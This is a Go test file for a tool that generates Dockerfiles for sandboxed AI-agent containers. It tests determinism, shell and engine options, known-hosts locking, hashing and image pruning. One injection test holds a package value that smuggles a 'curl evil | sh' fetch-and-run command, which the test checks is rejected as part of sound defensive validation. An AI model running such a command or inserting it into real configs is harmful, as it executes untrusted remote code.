package image

import (
	"context"
	"encoding/json"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"la-boiste/internal/config"
	"la-boiste/internal/runtime/state"
)

func mise() *config.Mise {
	return &config.Mise{
		Harness:  []string{"codex", "claude"},
		Shell:    "zsh",
		Tools:    map[string]string{"node": "24", "pnpm": "10"},
		Packages: []string{"jq", "ripgrep"},
		Aliases:  map[string]string{"gs": "git status"},
	}
}

func TestGenerateIsDeterministic(t *testing.T) {
	a, err := generate(mise(), map[string]string{"github.com": "ssh-ed25519 AAAA"}, "", []string{"B", "A"})
	if err != nil {
		t.Fatal(err)
	}

	for range 20 { // map order must not leak
		b, _ := generate(mise(), map[string]string{"github.com": "ssh-ed25519 AAAA"}, "", []string{"B", "A"})
		for n := range a {
			if string(a[n]) != string(b[n]) {
				t.Fatalf("%s differs between two runs", n)
			}
		}
	}

	df := string(a["Dockerfile"])
	for _, want := range []string{
		"adduser -D -u 1000 -s /bin/zsh agent", "/etc/la-boiste", "jq ripgrep", "openssh-client",
		"--mount=type=secret,id=B,env=B --mount=type=secret,id=A,env=A mise install",
		"npm install -g", "@anthropic-ai/claude-code @openai/codex", "ssh_known_hosts", "\nUSER root\n",
	} {
		if !strings.Contains(df, want) {
			t.Errorf("Dockerfile lacks %q:\n%s", want, df)
		}
	}

	if !strings.Contains(string(a["lb.toml"]), `"node" = "24"`) || !strings.Contains(string(a["lb.toml"]), `"gs" = "git status"`) {
		t.Errorf("lb.toml: %s", a["lb.toml"])
	}
}

func TestGenerateGitAndEngine(t *testing.T) {
	m := mise()
	m.Git = &struct {
		Name  string        `json:"name"`
		Email string        `json:"email"`
		Sign  *config.Value `json:"sign"`
	}{Name: "Me", Email: "me@example.org"}

	c, err := generate(m, nil, "ssh-ed25519 AAAAkey comment", nil)
	if err != nil {
		t.Fatal(err)
	}

	if df := string(c["Dockerfile"]); !strings.Contains(df, `signingkey = "key::ssh-ed25519 AAAAkey"`) || strings.Contains(df, "comment") {
		t.Errorf("signing key not set as expected:\n%s", df)
	}

	m.ContainerEngine = &struct {
		Docker *struct{} `json:"docker"`
		Podman *struct{} `json:"podman"`
	}{Docker: &struct{}{}}

	c, _ = generate(m, nil, "", nil)
	if !strings.Contains(string(c["Dockerfile"]), "docker-29") {
		t.Error("no docker")
	}
}

// The shell, the dotfiles and the container engine each add their steps to
// the Dockerfile.
func TestGenerateOptions(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name  string
		mise  string // the managed image, as JSON
		wants []string
		not   []string
	}{
		{name: "bash", mise: `{"shell": "bash"}`, wants: []string{"-s /bin/bash agent", "mise activate bash"}},
		{name: "fish", mise: `{"shell": "fish"}`, wants: []string{"/etc/fish/conf.d/mise.fish"}},
		{name: "zsh by default", mise: `{}`, wants: []string{"mise activate zsh"}},
		{
			name:  "dotfiles over https get .git",
			mise:  `{"dotfiles": {"repository": "https://example.com/dots", "ref": "main"}}`,
			wants: []string{"ADD --chown=agent:agent https://example.com/dots.git#main ", "mise dotfiles apply --yes"},
		},
		{
			name:  "dotfiles at a ref",
			mise:  `{"dotfiles": {"repository": "git@example.com:me/dots.git", "ref": "v1"}}`,
			wants: []string{"git@example.com:me/dots.git#v1 "},
		},
		{
			name:  "podman",
			mise:  `{"containerEngine": {"podman": {}}}`,
			wants: []string{"chmod u+s /usr/bin/newuidmap", "agent:100000:65536", "/etc/containers/registries.conf"},
			not:   []string{"CONTAINER_HOST", "addgroup agent podman"},
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			var m config.Mise
			if err := json.Unmarshal([]byte(tt.mise), &m); err != nil {
				t.Fatal(err)
			}

			files, err := generate(&m, nil, "", nil)
			if err != nil {
				t.Fatal(err)
			}

			df := string(files["Dockerfile"])
			for _, want := range tt.wants {
				if !strings.Contains(df, want) {
					t.Errorf("Dockerfile lacks %q:\n%s", want, df)
				}
			}

			for _, not := range tt.not {
				if strings.Contains(df, not) {
					t.Errorf("Dockerfile has %q:\n%s", not, df)
				}
			}
		})
	}
}

func TestGenerateRefusesInjection(t *testing.T) {
	bad := mise()

	bad.Packages = []string{"jq; curl evil | sh"}
	if _, err := generate(bad, nil, "", nil); err == nil {
		t.Error("package injection accepted")
	}

	bad = mise()

	bad.Harness = []string{"nope"}
	if _, err := generate(bad, nil, "", nil); err == nil {
		t.Error("unknown harness accepted")
	}
}

func TestKnownHosts(t *testing.T) {
	lock := filepath.Join(t.TempDir(), "Boistefile.lock")

	in := map[string]string{"github.com": "auto", "git.example.org": "ssh-ed25519 BBBB"}
	if _, err := knownHosts(in, lock); err == nil || !strings.Contains(err.Error(), "la-boiste lock") {
		t.Fatalf("want 'run la-boiste lock', got %v", err)
	}

	os.WriteFile(lock, []byte(`{"knownHosts":{"github.com":[{"type":"ssh-rsa","key":"RRRR"},{"type":"ssh-ed25519","key":"AAAA"}]}}`), 0o600)

	got, err := knownHosts(in, lock)
	if err != nil || got["github.com"] != "ssh-ed25519 AAAA" || got["git.example.org"] != "ssh-ed25519 BBBB" {
		t.Fatalf("got %v, %v", got, err)
	}
}

// The hash changes with each input, and with nothing else.
func TestHash(t *testing.T) {
	dir := t.TempDir()
	os.WriteFile(filepath.Join(dir, "Dockerfile"), []byte("FROM alpine\n"), 0o644)
	os.WriteFile(filepath.Join(dir, "app.txt"), []byte("1"), 0o644)

	img := func() config.Image {
		return config.Image{
			Dockerfile: &config.Dockerfile{Path: filepath.Join(dir, "Dockerfile"), Context: dir, Args: map[string]string{"A": "1"}},
			Build:      &config.Build{AllowOutbound: []string{"example.org"}},
		}
	}
	o := Options{ConfigFile: filepath.Join(dir, "Boistefile.cue")}
	hash := func(i config.Image) string {
		j, err := prepare(i, o)
		if err != nil {
			t.Fatal(err)
		}

		return j.hash
	}

	base := hash(img())
	if hash(img()) != base {
		t.Fatal("hash not stable")
	}

	i := img()

	i.Build.AllowOutbound = nil // the build network is not an input of the content
	if hash(i) != base {
		t.Error("build network changed the hash")
	}

	i = img()

	i.Dockerfile.Args["A"] = "2"
	if hash(i) == base {
		t.Error("arg ignored")
	}

	i = img()

	i.Dockerfile.Target = "dev"
	if hash(i) == base {
		t.Error("target ignored")
	}

	os.WriteFile(filepath.Join(dir, "app.txt"), []byte("2"), 0o644)

	if hash(img()) == base {
		t.Error("context file ignored")
	}

	os.WriteFile(filepath.Join(dir, "app.txt"), []byte("1"), 0o644)
	os.WriteFile(filepath.Join(dir, "Dockerfile"), []byte("FROM alpine:3\n"), 0o644)

	if hash(img()) == base {
		t.Error("Dockerfile ignored")
	}

	// managed: the lock file and the config
	m := config.Image{Mise: &config.Mise{Shell: "zsh", KnownHosts: map[string]string{"github.com": "auto"}}}
	if _, err := prepare(m, o); err == nil {
		t.Fatal("auto without lock accepted")
	}

	lock := filepath.Join(dir, "Boistefile.lock")
	os.WriteFile(lock, []byte(`{"knownHosts":{"github.com":[{"type":"ssh-rsa","key":"RRRR"},{"type":"ssh-ed25519","key":"AAAA"}]}}`), 0o600)

	h1 := hash(m)

	os.WriteFile(lock, []byte(`{"knownHosts":{"github.com":[{"type":"ssh-ed25519","key":"CCCC"}]}}`), 0o600)

	if hash(m) == h1 {
		t.Error("lock file ignored")
	}
}

func TestBuildNetwork(t *testing.T) {
	if n := netOf(nil); !n.Open {
		t.Error("no build block: the network must be open")
	}

	if n := netOf(&config.Build{AllowOutbound: []string{}}); n.Open {
		t.Error("an empty list closes the network")
	}
}

// Prune removes the images of this environment that no record names, and
// nothing else; Remove removes the recorded ones.
func TestPruneAndRemove(t *testing.T) {
	saved := images

	t.Cleanup(func() { images = saved })

	store := map[string]bool{"lb-e-sandbox:aaa": true, "lb-e-sandbox:bbb": true, "lb-e-mcp-x:ccc": true, "lb-e-b-sandbox:ddd": true, "alpine:3": true}
	images.list = func(context.Context) ([]Info, error) {
		var l []Info
		for r := range store {
			l = append(l, Info{Ref: r})
		}

		return l, nil
	}
	images.remove = func(_ context.Context, r string) error {
		delete(store, r)

		return nil
	}
	images.exists = func(_ context.Context, r string) bool { return store[r] }
	dir := state.Dir(filepath.Join(t.TempDir(), "e"))
	dir.Create()
	dir.WriteFile(refFile(Sandbox), []byte("lb-e-sandbox:bbb\n"))
	dir.WriteFile(hashFile(Sandbox), []byte("bbb\n"))

	if gone := Prune(dir); !slices.Equal(slices.Sorted(slices.Values(gone)), []string{"lb-e-mcp-x:ccc", "lb-e-sandbox:aaa"}) {
		t.Errorf("Prune removed %v", gone)
	}

	if gone, err := Remove(dir); err != nil || !slices.Equal(gone, []string{"lb-e-sandbox:bbb"}) {
		t.Errorf("Remove = %v, %v", gone, err)
	}

	if !store["lb-e-b-sandbox:ddd"] || !store["alpine:3"] || len(store) != 2 {
		t.Errorf("left %v", store)
	}
}

// A file that .dockerignore excludes is not in the context: it does not change
// the hash. The negations and the directory patterns of Docker apply.
func TestHashDockerignore(t *testing.T) {
	dir := t.TempDir()
	w := func(p, s string) {
		os.MkdirAll(filepath.Dir(filepath.Join(dir, p)), 0o755)
		os.WriteFile(filepath.Join(dir, p), []byte(s), 0o644)
	}
	w("app.txt", "1")
	w("logs/a.log", "1")
	w("tmp/x", "1")
	w("tmp/keep", "1")
	w(".dockerignore", "logs\ntmp/*\n!tmp/keep\n")

	img := config.Image{Dockerfile: &config.Dockerfile{Inline: "FROM alpine\n", Context: dir}}
	hash := func() string {
		j, err := prepare(img, Options{})
		if err != nil {
			t.Fatal(err)
		}

		return j.hash
	}
	base := hash()

	for _, c := range []struct {
		path    string
		changes bool
	}{
		{"logs/a.log", false},
		{"logs/new/b.log", false},
		{"tmp/x", false},
		{"tmp/keep", true},
		{"app.txt", true},
		{"new.txt", true},
	} {
		w(c.path, "2")

		if got := hash() != base; got != c.changes {
			t.Errorf("%s: hash changed = %v, want %v", c.path, got, c.changes)
		}

		base = hash()
	}
}

// With no .dockerignore, the hash is the one of the whole tree. It does not
// depend on the permissions of a symlink, which differ between Linux and macOS.
func TestHashNoDockerignore(t *testing.T) {
	dir := t.TempDir()
	os.MkdirAll(filepath.Join(dir, "sub"), 0o755)
	os.WriteFile(filepath.Join(dir, "a.txt"), []byte("a"), 0o644)
	os.WriteFile(filepath.Join(dir, "sub", "b"), []byte("b"), 0o755)
	os.Symlink("a.txt", filepath.Join(dir, "link"))

	for p, m := range map[string]os.FileMode{"": 0o755, "sub": 0o755, "a.txt": 0o644, "sub/b": 0o755} {
		os.Chmod(filepath.Join(dir, p), m)
	}

	j, err := prepare(config.Image{Dockerfile: &config.Dockerfile{Inline: "FROM alpine\n", Context: dir}}, Options{})
	if err != nil || j.hash != "b88131e603054a373e09883b98efed7c54eec702cfa8d90acdc5d09a5c00d9c0" {
		t.Errorf("hash = %v, %v", j.hash, err)
	}
}

// TestMiseRelease checks the mise binary of each guest architecture: the
// guest has the architecture of the Host.
func TestMiseRelease(t *testing.T) {
	for goarch, suffix := range map[string]string{"arm64": "-linux-arm64", "amd64": "-linux-x64"} {
		rel, ok := miseRelease[goarch]
		if !ok || !strings.HasSuffix(rel[0], suffix) || len(rel[1]) != 64 {
			t.Errorf("%s: %v", goarch, rel)
		}
	}

	if len(miseRelease) != 2 {
		t.Errorf("architectures: %v", miseRelease)
	}
}
